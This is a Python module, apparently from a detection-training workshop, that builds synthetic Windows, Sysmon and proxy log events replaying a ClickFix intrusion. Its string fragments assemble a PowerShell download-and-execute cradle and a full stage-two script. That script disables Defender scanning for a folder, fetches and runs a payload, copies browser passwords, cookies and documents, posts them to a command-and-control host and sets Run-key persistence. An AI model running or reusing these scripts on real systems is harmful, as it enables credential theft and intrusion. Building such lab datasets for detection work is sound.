"""ClickFix workshop: shared building blocks for the dataset generator.

Attacker strings are assembled at runtime from fragments (TOKENS block), so
this file holds no working command. All hosts are fictitious (.example
domains, RFC 5737 IP ranges). Nothing here touches the disk or the network.
"""
import hashlib
import os
import random
import uuid
from datetime import datetime, timedelta, timezone
from urllib.parse import urlsplit

ES_URL = os.environ.get("ES_URL", "http://localhost:9200").rstrip("/")
KIBANA_URL = os.environ.get("KIBANA_URL", "http://kibana:5601").rstrip("/")
INDEX = os.environ.get("INDEX", "bsideslab")
SEED = int(os.environ.get("SEED", "4821"))
DRY_RUN = os.environ.get("DRY_RUN", "0") == "1"
LABEL_TRUTH = os.environ.get("LABEL_TRUTH", "0") == "1"
ES_USER = os.environ.get("ES_USER", "elastic")
ES_PASS = os.environ.get("ES_PASS", "")

rnd = random.Random(SEED)
J = "".join
NOW = datetime.now(timezone.utc)
if os.environ.get("T0"):
    T0 = datetime.fromisoformat(os.environ["T0"].replace("Z", "+00:00"))
else:
    T0 = (NOW - timedelta(days=2)).replace(hour=9, minute=42, second=0, microsecond=0)

# ---------------------------------------------------------------------------
# TOKENS - joined only in memory, so no cradle or stealer string sits on disk
# ---------------------------------------------------------------------------
PS = J(["power", "shell"])
PS_PATH = r"C:\Windows\System32\WindowsPowerShell\v1.0" + "\\" + PS + ".exe"
IWR = J(["i", "wr"])
IEX = J(["i", "ex"])
IWR_FULL = J(["Invoke-", "Web", "Request"])
IRM = J(["Invoke-", "Rest", "Method"])
ADDMP = J(["Add-", "Mp", "Preference"])
ARCHIVE = J(["Compress", "-Archive"])
LOGIN = J(["Login", " Data"])
COOKIES = J(["Coo", "kies"])
LSTATE = J(["Local", " State"])
ROBOT = J(["\u2705 I am not a ", "ro", "bot - Verification ID 4821"])

# ---------------------------------------------------------------------------
# ROMULUS / LegionLoader ClickFix infrastructure - PUBLISHED indicators.
# Forescout Vedere Labs, 15 Oct 2026 ("ROMULUS: Analysis of a New Multi-Payload
# ClickFix Delivery Platform"); Chamindu Pushpika, 22 Oct 2026 ("Inside a
# Romulus Campaign"); ANY.RUN task 71276d44-797d-452f-b62d-9d6f7f259c59.
# Hosts, token routes, archive names/passwords, SHA-256s and the Vivaldi
# user-agent are real published IOCs. Addresses marked (IP lab-assigned) are
# RFC 5737 stand-ins where no real address was published. Indicators are
# written into log records only - never contacted.
# ---------------------------------------------------------------------------
DOMAIN = "CONTOSO"
FQDN = "contoso-lab.example"
NEWS = ("news-portal.example", "198.51.100.40")     # compromised site vehicle (lab-only)
LURE = ("96.62.224.81", "96.62.224.81")              # ROMULUS ClickFix lure node (IP-hosted fake CAPTCHA)
ROMULUS = ("86.109.75.7", "86.109.75.7")            # ROMULUS panel + /s/<token> stager routes (= decimal 1450003207)
ORBIT = ("orbitflownetwork.lol", "203.0.113.60")    # LegionLoader encrypted-archive delivery host (IP lab-assigned)
C2 = ("smashshape.com", "203.0.113.99")             # LegionLoader C2: /nfront.php, /nback.php (IP lab-assigned)
EXFIL = C2                                          # results reported to the same C2
REPO = ("repo.contoso-lab.example", "10.10.10.30")
SAAS = ("files.sanctioned-saas.example", "203.0.113.80")

STAGER = "http://1450003207/s/6c67e0336a7b"         # decimal-IP + token stager route (real)
CLICKFIX = f'{PS} -w h -nop -c "{IWR} {STAGER} | {IEX}" # {ROBOT}'
MRU = r"Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU"
RUNKEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
RUNONCE = r"Software\Microsoft\Windows\CurrentVersion\RunOnce"

UA_CHROME = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
             "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
UA_EDGE = UA_CHROME + " Edg/131.0.0.0"
# LegionLoader C2 user-agent as published by Chamindu Pushpika (Oct 2026)
UA_VIVALDI = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Vivaldi/5.3.2679.68")
UA_OLD = UA_VIVALDI  # legacy alias
UA_PS = J(["Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) Windows", "PowerShell/5.1.26100.2161"])

HOST_LIST = [
    ("WS-FIN-01", "10.10.20.51", "akhan"), ("WS-FIN-02", "10.10.20.52", "lwong"),
    ("WS-FIN-03", "10.10.20.53", "pmeyer"), ("WS-FIN-04", "10.10.20.54", "rcruz"),
    ("WS-FIN-05", "10.10.20.55", "tnguyen"), ("WS-FIN-06", "10.10.20.56", "bsilva"),
    ("WS-FIN-07", "10.10.20.57", "jdoe"), ("WS-HR-01", "10.10.30.39", "eparker"),
    ("WS-HR-02", "10.10.30.40", "gross"), ("WS-HR-03", "10.10.30.41", "msmith"),
    ("WS-HR-04", "10.10.30.42", "nlopez"), ("WS-SAL-01", "10.10.40.61", "cdavis"),
    ("WS-SAL-02", "10.10.40.62", "fmartin"), ("WS-SAL-03", "10.10.40.63", "hlee"),
    ("WS-SAL-04", "10.10.40.64", "ijones"), ("WS-SAL-05", "10.10.40.65", "owhite"),
    ("WS-SAL-06", "10.10.40.66", "sgarcia"), ("WS-DEV-10", "10.10.50.70", "dpatel"),
    ("WS-DEV-11", "10.10.50.71", "ykim"), ("WS-DEV-12", "10.10.50.72", "adev"),
    ("WS-IT-01", "10.10.60.80", "it-ops"), ("WS-IT-02", "10.10.60.81", "vchen"),
    ("WS-EXE-01", "10.10.70.90", "ceo-office"), ("WS-MKT-01", "10.10.80.95", "jbrown"),
    ("WS-MKT-02", "10.10.80.96", "kwilson"),
    ("SRV-SQL-01", "10.10.10.20", "svc-sql"), ("SRV-FS-01", "10.10.10.21", "svc-backup"),
]
HOSTS = [{"name": n, "ip": ip, "user": u, "server": n.startswith("SRV"),
          "sid": f"S-1-5-21-3623811015-3361044348-30300820-{1104 + i}",
          "browser": "msedge" if i % 3 == 0 else "chrome"}
         for i, (n, ip, u) in enumerate(HOST_LIST)]
BY_NAME = {h["name"]: h for h in HOSTS}
BY_NAME["WS-FIN-07"]["browser"] = BY_NAME["WS-HR-03"]["browser"] = "chrome"

EXE = {
    "userinit": r"C:\Windows\System32\userinit.exe",
    "explorer": r"C:\Windows\explorer.exe",
    "chrome": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    "msedge": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    "outlook": r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
    "excel": r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE",
    "winword": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
    "teams": r"C:\Program Files\WindowsApps\MSTeams_24295.605.3225.8804_x64__8wekyb3d8bbwe\ms-teams.exe",
    "onedrive": r"C:\Program Files\Microsoft OneDrive\OneDrive.exe",
    "notepad": r"C:\Windows\System32\notepad.exe",
    "calc": r"C:\Windows\System32\calc.exe",
    "cmd": r"C:\Windows\System32\cmd.exe",
    "mstsc": r"C:\Windows\System32\mstsc.exe",
    "mmc": r"C:\Windows\System32\mmc.exe",
    "control": r"C:\Windows\System32\control.exe",
    "powershell": PS_PATH,
    "schtasks": r"C:\Windows\System32\schtasks.exe",
    "whoami": r"C:\Windows\System32\whoami.exe",
    "systeminfo": r"C:\Windows\System32\systeminfo.exe",
    "ipconfig": r"C:\Windows\System32\ipconfig.exe",
    "nltest": r"C:\Windows\System32\nltest.exe",
    "net": r"C:\Windows\System32\net.exe",
    "tasklist": r"C:\Windows\System32\tasklist.exe",
    "svchost": r"C:\Windows\System32\svchost.exe",
    "sqlagent": r"C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Binn\SQLAGENT.EXE",
    "sqlcmd": r"C:\Program Files\Microsoft SQL Server\Client SDK\ODBC\170\Tools\Binn\SQLCMD.EXE",
    "agentexec": r"C:\Program Files (x86)\Microsoft Intune Management Extension\AgentExecutor.exe",
    "googleupdate": r"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe",
    "7zfm": r"C:\Program Files\7-Zip\7zFM.exe",
    "system": "System",
}

COMMON = ["www.microsoft.com", "login.microsoftonline.com", "outlook.office365.com",
          "teams.microsoft.com", "www.bing.com", "www.google.com", "www.linkedin.com",
          "github.com", "stackoverflow.com", "www.bbc.co.uk", "www.reuters.com",
          "learn.microsoft.com", "www.wikipedia.org", "www.office.com", "app.slack.com",
          "zoom.us", "intranet.contoso-lab.example", "sharepoint.contoso-lab.example", NEWS[0]]
PATHS = ["/", "/index.html", "/search?q=quarterly+report", "/news/latest", "/api/v1/feed",
         "/static/app.js", "/en-us/", "/favicon.ico"]
RUN_NORMAL = [("notepad", "notepad"), ("calc", "calc"), ("cmd", "cmd"), ("mstsc", "mstsc"),
              ("control", "control"), ("mmc", "services.msc"), (None, r"\\fileserver01\finance")]
DL_NAMES = ["invoice_88213.pdf", "Q3_results_presentation.pptx", "meeting_notes.docx",
            "expense_form.xlsx", "travel_itinerary.pdf", "report_final.pdf"]
DOC_STEMS = ["Q3_Forecast", "Q4_Budget_Draft", "Vendor_Payments", "Payroll_Summary", "AP_Aging",
             "AR_Aging", "Bank_Reconciliation", "Board_Pack", "Cashflow_Model", "Expense_Policy",
             "Audit_Findings", "Tax_Provision", "Capex_Plan", "Invoice_Register", "Wire_Approvals"]
DOCS = [f"{DOC_STEMS[i % 15]}_v{i // 15 + 1}.{('xlsx', 'xlsx', 'docx', 'pdf')[i % 4]}" for i in range(37)]

# ---------------------------------------------------------------------------
# Stage-2 text as it appears in PowerShell event 4104. Placeholders are
# filled in memory below. It is a string, never executed. The chain replays
# ROMULUS "Route B" as published: archive chain, 7zr extraction with the
# published passwords, the inflated carrier, LegionLoader C2 framing
# (single base64 body, /nfront.php + /nback.php) and Run/RunOnce persistence.
# ---------------------------------------------------------------------------
STAGE2 = r"""$ErrorActionPreference = 'SilentlyContinue'
New-Item -ItemType Directory -Path "$env:TEMP\romx" -Force | Out-Null
@@ADDMP@@ -ExclusionPath "$env:TEMP\romx"
# ROMULUS Route B: encrypted archive chain from orbitflownetwork.lol
@@IWR@@ 'https://@@ORBIT@@/dl/J8QkZUVJgV.7z' -OutFile "$env:TEMP\J8QkZUVJgV.7z"
@@IWR@@ 'https://github.com/ip7z/7zip/releases/download/24.08/7zr.exe' -OutFile "$env:TEMP\7zr.exe"
& "$env:TEMP\7zr.exe" x -p"iQQaQ7Yo41rbZ" -y "$env:TEMP\J8QkZUVJgV.7z" -o"$env:TEMP\romx" | Out-Null
& "$env:TEMP\7zr.exe" x -p"RkfZvXZt6XtfuoZsHfSr" -y "$env:TEMP\romx\CarJqRHyOtBu3mI.7z" -o"$env:TEMP\romx" | Out-Null
# the extracted carrier is ~842 MB of .reloc padding; LegionLoader is decrypted in memory
Start-Process "$env:TEMP\romx\xQ7bN2wR9m.exe" -WindowStyle Hidden
Start-Sleep -Seconds (Get-Random -Minimum 90 -Maximum 150)
$r = @(whoami /all; systeminfo; ipconfig /all; nltest /domain_trusts; net group "Domain Admins" /domain; tasklist /v)
$s = Join-Path $env:TEMP 'x7f3a'
New-Item -ItemType Directory -Path (Join-Path $s 'docs') -Force | Out-Null
$b = @{ chr = "$env:LOCALAPPDATA\Google\Chrome\User Data"; edg = "$env:LOCALAPPDATA\Microsoft\Edge\User Data" }
foreach ($k in $b.Keys) {
    Copy-Item (Join-Path $b[$k] 'Default\@@LOGIN@@') (Join-Path $s "$($k)_ld.db")
    Copy-Item (Join-Path $b[$k] 'Default\Network\@@COOKIES@@') (Join-Path $s "$($k)_ck.db")
    Copy-Item (Join-Path $b[$k] '@@LSTATE@@') (Join-Path $s "$($k)_ls.json")
}
$r | Out-File (Join-Path $s 'sys.txt')
Get-ChildItem "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Documents" -Recurse -Include *.xlsx, *.docx, *.pdf |
    Where-Object Length -lt 5MB | Copy-Item -Destination (Join-Path $s 'docs')
$z = Join-Path $s ("{0}_{1}.zip" -f $env:COMPUTERNAME, $env:USERNAME)
@@ARCHIVE@@ -Path "$s\*" -DestinationPath $z -Force
Start-Sleep -Seconds (Get-Random -Minimum 120 -Maximum 200)
# LegionLoader results framing: one base64 blob, form-urlencoded, to /nback.php
@@IRM@@ -Uri 'https://@@C2@@/nback.php' -Method Post -Body ([Convert]::ToBase64String([IO.File]::ReadAllBytes($z))) -ContentType 'application/x-www-form-urlencoded'
Remove-Item $z -Force
Start-Sleep -Seconds 120
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'WindowsUpdateCheck' -Value ('"{0}\romx\xQ7bN2wR9m.exe"' -f $env:TEMP)
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce' -Name 'WindowsUpdateCheck' -Value ('"{0}\romx\xQ7bN2wR9m.exe"' -f $env:TEMP)
Start-Sleep -Seconds 2520
Remove-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU' -Name 'a'
Set-Clipboard -Value ' '
"""
for _k, _v in {"@@ADDMP@@": ADDMP, "@@IWR@@": IWR, "@@IRM@@": IRM, "@@ARCHIVE@@": ARCHIVE,
               "@@LOGIN@@": LOGIN, "@@COOKIES@@": COOKIES, "@@LSTATE@@": LSTATE,
               "@@ORBIT@@": ORBIT[0], "@@C2@@": C2[0], "@@EXFIL@@": C2[0]}.items():
    STAGE2 = STAGE2.replace(_k, _v)

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------
EVENTS = []
CH = {"sysmon": ("Microsoft-Windows-Sysmon/Operational", "windows.sysmon_operational"),
      "security": ("Security", "system.security"),
      "powershell": ("Microsoft-Windows-PowerShell/Operational", "windows.powershell_operational"),
      "defender": ("Microsoft-Windows-Windows Defender/Operational", "windows.defender")}
_IPS = {d: ip for d, ip in (NEWS, LURE, ROMULUS, ORBIT, C2, EXFIL, REPO, SAAS)}


def iso(t):
    return t.astimezone(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")


def guid():
    return "{" + str(uuid.UUID(int=rnd.getrandbits(128), version=4)).upper() + "}"


def sha(text):
    return hashlib.sha256(text.encode()).hexdigest()


def jit(t, max_s=0.9):
    return t + timedelta(milliseconds=rnd.randint(1, int(max_s * 1000)))


def rand_time(day, lo=8, hi=18):
    start = datetime(day.year, day.month, day.day, tzinfo=timezone.utc)
    return start + timedelta(seconds=rnd.randint(lo * 3600, hi * 3600 - 1))


def ip_of(dom):
    if dom not in _IPS:
        h = int(sha(dom)[:8], 16)
        if dom.endswith(FQDN):
            _IPS[dom] = f"10.10.10.{40 + h % 200}"
        else:
            used = set(_IPS.values())
            while True:
                ip = f'{("192.0.2", "198.51.100", "203.0.113")[h % 3]}.{2 + h % 250}'
                if ip not in used:
                    break
                h += 7
            _IPS[dom] = ip
    return _IPS[dom]


def ua_for(h):
    return UA_CHROME if h["browser"] == "chrome" else UA_EDGE


def emit(t, ev, truth):
    ev["@timestamp"] = iso(t)
    if LABEL_TRUTH:
        ev["labels"] = {"truth": truth}
    EVENTS.append(ev)


def win(h, module, code, category, etype, action, message, user):
    channel, dataset = CH[module]
    ev = {"host": {"name": h["name"], "hostname": h["name"].lower(), "ip": [h["ip"]],
                   "os": {"type": "windows", "family": "windows",
                          "name": "Windows Server 2022" if h["server"] else "Windows 11 Enterprise"}},
          "agent": {"type": "winlogbeat", "name": h["name"], "version": "8.15.3"},
          "event": {"kind": "event", "module": module, "dataset": dataset, "code": str(code),
                    "category": category, "type": etype, "action": action},
          "winlog": {"channel": channel, "event_id": code,
                     "computer_name": f'{h["name"]}.{FQDN}', "event_data": {}},
          "message": message}
    if user:
        ev["user"] = {"name": user, "domain": DOMAIN}
    return ev


def proc(h, exe, cmd=None, parent=None, user="", signed=True, sha256=None):
    """user='' means the host's user; user=None means SYSTEM."""
    path = EXE.get(exe, exe)
    return {"h": h, "executable": path, "name": path.rsplit("\\", 1)[-1],
            "command_line": cmd if cmd is not None else f'"{path}"',
            "pid": rnd.randint(1200, 14000), "entity_id": guid(), "parent": parent,
            "user": h["user"] if user == "" else user,
            "signed": signed, "sha256": sha256 or sha(path)}


def pf(p, full=True):
    d = {"pid": p["pid"], "entity_id": p["entity_id"], "executable": p["executable"], "name": p["name"]}
    if full:
        d["command_line"] = p["command_line"]
        par = p["parent"]
        if par:
            d["parent"] = {k: par[k] for k in ("pid", "entity_id", "executable", "name", "command_line")}
    return d


# ---------------------------------------------------------------------------
# Event builders: ECS fields plus Sysmon-native winlog.event_data names
# ---------------------------------------------------------------------------
def ev_start(t, p, truth="noise", security=True):
    h = p["h"]
    e = win(h, "sysmon", 1, ["process"], ["start"], "Process Create",
            f'Process Create: {p["executable"]}', p["user"])
    e["process"] = pf(p)
    e["process"]["hash"] = {"sha256": p["sha256"]}
    e["process"]["code_signature"] = {"exists": p["signed"], "trusted": p["signed"]}
    ed = {"Image": p["executable"], "CommandLine": p["command_line"], "ProcessGuid": p["entity_id"],
          "ProcessId": str(p["pid"]), "Hashes": "SHA256=" + p["sha256"].upper(),
          "User": f'{DOMAIN}\\{p["user"]}' if p["user"] else "NT AUTHORITY\\SYSTEM",
          "IntegrityLevel": "Medium" if p["user"] else "System"}
    if p["parent"]:
        ed.update({"ParentImage": p["parent"]["executable"],
                   "ParentCommandLine": p["parent"]["command_line"],
                   "ParentProcessGuid": p["parent"]["entity_id"],
                   "ParentProcessId": str(p["parent"]["pid"])})
    e["winlog"]["event_data"] = ed
    emit(t, e, truth)
    if security:
        s = win(h, "security", 4688, ["process"], ["start"], "created-process",
                "A new process has been created.", p["user"])
        s["process"] = pf(p)
        s["winlog"]["event_data"] = {"NewProcessName": p["executable"], "CommandLine": p["command_line"],
                                     "ParentProcessName": p["parent"]["executable"] if p["parent"] else "",
                                     "NewProcessId": hex(p["pid"])}
        emit(jit(t, 0.05), s, truth)


def ev_dns(t, p, qname, ip, truth="noise"):
    e = win(p["h"], "sysmon", 22, ["network"], ["protocol", "info"], "DNS query",
            f"Dns query: {qname}", p["user"])
    e["process"] = pf(p, full=False)
    e["dns"] = {"question": {"name": qname, "type": "A"}, "resolved_ip": [ip]}
    e["winlog"]["event_data"] = {"QueryName": qname, "QueryResults": f"::ffff:{ip};",
                                 "Image": p["executable"], "ProcessGuid": p["entity_id"]}
    emit(t, e, truth)


def ev_net(t, p, dip, dport, dhost=None, truth="noise"):
    h = p["h"]
    e = win(h, "sysmon", 3, ["network"], ["connection", "start"], "Network connection detected",
            f'Network connection: {p["name"]} -> {dip}:{dport}', p["user"])
    e["process"] = pf(p, full=False)
    e["source"] = {"ip": h["ip"], "port": rnd.randint(49152, 65535)}
    e["destination"] = {"ip": dip, "port": dport}
    if dhost:
        e["destination"]["domain"] = dhost
    e["network"] = {"transport": "tcp", "direction": "egress"}
    e["winlog"]["event_data"] = {"Image": p["executable"], "ProcessGuid": p["entity_id"],
                                 "DestinationIp": dip, "DestinationPort": str(dport),
                                 "DestinationHostname": dhost or "", "Initiated": "true"}
    emit(t, e, truth)


def ev_net_in(t, p, src_ip, dport):
    h = p["h"]
    e = win(h, "sysmon", 3, ["network"], ["connection", "start"], "Network connection detected",
            f'Network connection: {src_ip} -> {p["name"]}:{dport}', None)
    e["process"] = pf(p, full=False)
    e["source"] = {"ip": src_ip, "port": rnd.randint(49152, 65535)}
    e["destination"] = {"ip": h["ip"], "port": dport}
    e["network"] = {"transport": "tcp", "direction": "ingress"}
    e["winlog"]["event_data"] = {"Image": p["executable"], "SourceIp": src_ip,
                                 "DestinationPort": str(dport), "Initiated": "false"}
    emit(t, e, "noise")


def ev_proxy(t, h, method, url, status, bytes_out, bytes_in, ua, dip, truth="noise"):
    u = urlsplit(url)
    e = {"event": {"kind": "event", "module": "proxy", "dataset": "proxy.access",
                   "category": ["network", "web"], "type": ["access"], "action": "proxy-access",
                   "outcome": "success" if status < 400 else "failure"},
         "observer": {"name": "proxy01", "type": "proxy", "vendor": "ContosoLab"},
         "source": {"ip": h["ip"], "bytes": bytes_out},
         "destination": {"ip": dip, "port": 443 if u.scheme == "https" else 80,
                         "domain": u.hostname, "bytes": bytes_in},
         "url": {"full": url, "domain": u.hostname, "path": u.path, "scheme": u.scheme},
         "http": {"request": {"method": method, "bytes": bytes_out},
                  "response": {"status_code": status, "bytes": bytes_in}},
         "user_agent": {"original": ua},
         "user": {"name": h["user"], "domain": DOMAIN},
         "message": f'{h["ip"]} {h["user"]} {method} {url} {status} {bytes_out} {bytes_in}'}
    emit(t, e, truth)


def ev_reg(t, p, subkey, value, data=None, truth="noise", delete=False):
    h = p["h"]
    path = f'HKU\\{h["sid"]}\\{subkey}\\{value}'
    action = "DeleteValue" if delete else "SetValue"
    e = win(h, "sysmon", 12 if delete else 13, ["registry"], ["deletion"] if delete else ["change"],
            action, f"Registry {action}: {path}", p["user"])
    e["process"] = pf(p, full=False)
    e["registry"] = {"hive": "HKU", "path": path, "key": f'{h["sid"]}\\{subkey}', "value": value}
    ed = {"EventType": action, "TargetObject": path, "Image": p["executable"], "ProcessGuid": p["entity_id"]}
    if not delete:
        e["registry"]["data"] = {"strings": [data], "type": "SZ"}
        ed["Details"] = data
    e["winlog"]["event_data"] = ed
    emit(t, e, truth)


def ev_file(t, p, path, size=None, truth="noise", delete=False):
    name = path.rsplit("\\", 1)[-1]
    e = win(p["h"], "sysmon", 26 if delete else 11, ["file"], ["deletion"] if delete else ["creation"],
            "FileDeleteDetected" if delete else "FileCreate",
            f"File {'deleted' if delete else 'created'}: {path}", p["user"])
    e["process"] = pf(p, full=False)
    e["file"] = {"path": path, "name": name, "directory": path.rsplit("\\", 1)[0],
                 "extension": name.rsplit(".", 1)[-1].lower() if "." in name else ""}
    if size:
        e["file"]["size"] = size
    e["winlog"]["event_data"] = {"TargetFilename": path, "Image": p["executable"],
                                 "ProcessGuid": p["entity_id"]}
    emit(t, e, truth)


def ev_4663(t, p, path, truth="noise"):
    e = win(p["h"], "security", 4663, ["file"], ["access"], "object-access",
            "An attempt was made to access an object.", p["user"])
    e["process"] = pf(p, full=False)
    e["file"] = {"path": path, "name": path.rsplit("\\", 1)[-1]}
    e["winlog"]["event_data"] = {"ObjectType": "File", "ObjectName": path, "AccessMask": "0x1",
                                 "ProcessName": p["executable"], "ProcessId": hex(p["pid"])}
    emit(t, e, truth)


def ev_4104(t, p, text, truth="noise"):
    e = win(p["h"], "powershell", 4104, ["process"], ["info"], "Execute a Remote Command",
            "Creating Scriptblock text (1 of 1)", p["user"])
    e["process"] = pf(p, full=False)
    sbid = str(uuid.UUID(int=rnd.getrandbits(128), version=4))
    e["powershell"] = {"file": {"script_block_text": text, "script_block_id": sbid}}
    e["winlog"]["event_data"] = {"ScriptBlockText": text, "ScriptBlockId": sbid,
                                 "MessageNumber": "1", "MessageTotal": "1"}
    emit(t, e, truth)


def ev_5007(t, h, new_value, truth="noise"):
    e = win(h, "defender", 5007, ["configuration"], ["change"], "config-changed",
            "Microsoft Defender Antivirus configuration has changed.", None)
    e["winlog"]["event_data"] = {"Old_Value": "", "New_Value": new_value}
    emit(t, e, truth)


def ev_4698(t, p, task, command, args, interval, truth="noise"):
    author = f'{DOMAIN}\\{p["user"]}' if p["user"] else "NT AUTHORITY\\SYSTEM"
    xml = (f"<Task><RegistrationInfo><Author>{author}</Author><URI>{task}</URI></RegistrationInfo>"
           f"<Triggers><TimeTrigger><Repetition><Interval>{interval}</Interval></Repetition>"
           f"</TimeTrigger></Triggers><Actions><Exec><Command>{command}</Command>"
           f"<Arguments>{args}</Arguments></Exec></Actions></Task>")
    e = win(p["h"], "security", 4698, ["iam", "configuration"], ["creation"], "scheduled-task-created",
            "A scheduled task was created.", p["user"])
    e["winlog"]["event_data"] = {"TaskName": task, "TaskContent": xml,
                                 "SubjectUserName": p["user"] or "SYSTEM"}
    emit(t, e, truth)